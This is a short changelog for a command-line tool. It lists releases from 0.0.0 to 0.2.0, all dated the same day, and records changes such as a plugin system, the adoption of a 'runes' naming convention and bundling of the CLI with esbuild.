## [0.2.0] - 2026-04-17

### Changed
- Bundled CLI with esbuild for a lean global install.

---

## [0.1.0] - 2026-04-17

### Added
- Introduced plugin ecosystem, rune isolation, and composition.

---

## [0.0.6] - 2026-04-17

### Changed
- Migrated to the `runes` naming convention.

---

## [0.0.5] - 2026-04-17

### Changed
- Reworked global options parsing.

---

## [0.0.4] - 2026-04-17

### Fixed
- Fixed proper version update logic.

---

## [0.0.3] - 2026-04-17

### Changed
- Removed legacy handling code.

---

## [0.0.0] - 2026-04-17

### Added
- Initial release.
